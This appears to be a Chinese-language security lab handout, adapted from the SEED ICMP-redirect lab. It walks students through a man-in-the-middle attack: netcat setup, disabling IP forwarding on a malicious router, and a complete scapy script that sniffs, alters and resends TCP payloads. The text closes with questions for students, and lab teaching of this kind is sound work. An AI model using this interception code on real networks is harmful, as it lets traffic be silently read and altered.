ICMP 重定向攻击之后，受害者把你的恶意路由器（`10.9.0.111`）当作去往目的地 `192.168.60.5` 的路由器。于是它发往那里的所有数据包都经过恶意路由器。在这个任务里，你要在途中修改这些数据包。

> **Note:** 任务 1 的重定向大约持续五分钟；如果已经过期，就再发一次。

先用 `netcat` 连接一个 TCP 客户端和服务器：在 `host-b1` 标签页里运行第一条命令，在 `victim` 标签页里运行第二条。

```
On the destination, host-b1 (192.168.60.5), start the netcat server:
root@host-b1:~# nc -lp 9090

On the victim, connect to the server:
root@victim:~# nc 192.168.60.5 9090
```

连接建立后，在受害者上输入消息。每一行用一个 TCP 数据包发到目的主机，目的主机把它打印出来。

你的任务是把消息里出现的每一处你的名字（不带姓）换成一串 A。这串 A 必须和你的名字一样长。否则你会搞乱 TCP 序列号，整个 TCP 连接也就跟着乱了。

### 关闭 IP 转发

恶意路由器开着 IP 转发，所以它像路由器一样为别人转发数据包。做中间人攻击时，它必须停止转发，改为截获每个数据包，做一处修改，再发出一个新的数据包。为此，在 `mal-router` 标签页里关闭 IP 转发：

```
root@mal-router:~# sysctl net.ipv4.ip_forward=0
```

### 中间人代码

关闭 IP 转发后，由你的程序接手转发：它先修改受害者发往目的主机的数据包，再把它们发出去。这些数据包的目的地址不是恶意路由器，所以内核不会把它们交给任何程序，而是直接丢弃。不过嗅探程序仍能从内核拿到这些数据包。所以你要用嗅探加伪造的技术来实现这次中间人攻击。

SEED 的嗅探加伪造示例程序 `/home/seed/lab/mitm_sample.py` 会捕获 TCP 数据包，做一些修改后再发出去。在 `mal-router` 上运行它，那里的接口 `eth0` 就是连着局域网的接口。

```python
#!/usr/bin/env python3
from scapy.all import *

def spoof_pkt(pkt):
   newpkt = IP(bytes(pkt[IP]))
   del(newpkt.chksum)
   del(newpkt[TCP].payload)
   del(newpkt[TCP].chksum)

   if pkt[TCP].payload:
       data = pkt[TCP].payload.load
       print("*** %s, length: %d" % (data, len(data)))

       # Replace a pattern
       newdata = data.replace(b'seedlabs', b'AAAAAAAA')

       send(newpkt/newdata)
   else:
       send(newpkt)

f = 'tcp'
pkt = sniff(iface='eth0', filter=f, prn=spoof_pkt)
```

上面的代码会捕获所有 TCP 数据包，包括程序自己发出的那些，这会拖慢它。修改过滤器，让它不捕获自己发出的数据包。

> **Differs from SEED:** 提示符显示的是本实验的主机。

> **Questions:** 攻击成功之后：
>
> - 问题 4：你的中间人程序只需要捕获一个方向的流量。是哪个方向？为什么？
>
> - 问题 5：要捕获来自 A（`10.9.0.5`）的 `nc` 流量，过滤器可以用 A 的 IP 地址，也可以用它的 MAC 地址。两种可能都行，但其中一种不是好的选择，会带来问题。两种都试一试：哪个才是正确的选择？为什么？
